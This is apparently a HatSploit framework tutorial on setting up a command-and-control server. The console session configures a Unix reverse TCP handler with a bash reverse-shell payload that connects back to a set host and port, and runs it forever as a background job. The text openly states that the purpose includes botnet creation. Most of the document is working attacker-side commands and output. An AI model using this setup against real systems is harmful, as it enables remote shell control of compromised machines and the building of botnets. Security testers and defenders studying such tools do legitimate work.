C&C (C2C) Server is a computer controlled by an attacker or cybercriminal which is used to send commands to systems compromised by malware and receive stolen data from a target network. Many campaigns have been found using cloud-based services, such as webmail and file-sharing services, as C&C servers to blend in with normal traffic and avoid detection.

We can configure HatSploit to listen and collect connections for some purposes, for example **botnet** creation.

## Unix C2C Setup

For handling connections from Unix-like operating systems (iPhoneOS, Android, macOS, Linux, BSD) we can use `exploit/unix/handler/reverse_tcp` as our module for C2C server setup.

```
(hsf)> use exploit/unix/handler/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Handler)> show options
 
Module Options (exploit/unix/handler/reverse_tcp):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    FOREVER    no                               no          Start listener forever.     
    LHOST      0.0.0.0                          yes         Local host to listen on.    
    LPORT      8888                             yes         Local port to listen on.    
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.             
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value            Required    Description           
    ------    -----            --------    -----------           
    CBHOST    192.168.2.110    yes         Connect-back host.    
    CBPORT    8888             yes         Connect-back port.    
 
(hsf: exploit: Reverse TCP Handler)>
```

Now set `PAYLOAD` option and specify payload that should be executed on target system. I'll use default `unix/generic/bash_reverse_tcp`.

Then you need to set `FOREVER` option to `yes`, it is used to start TCP listener forever to handle unlimited connections.

```
(hsf: exploit: Reverse TCP Handler)> set forever yes
[i] FOREVER ==> yes 
(hsf: exploit: Reverse TCP Handler)>
```

After this execute `run -j` to run module in background.

```
(hsf: exploit: Reverse TCP Handler)> run -j
[*] Running module as a background job...
[i] Module started as a background job 0.
[*] Listening on port 8888...         
(hsf: exploit: Reverse TCP Handler)>
```

Congratulations! Our Unix-like systems C2C server now works.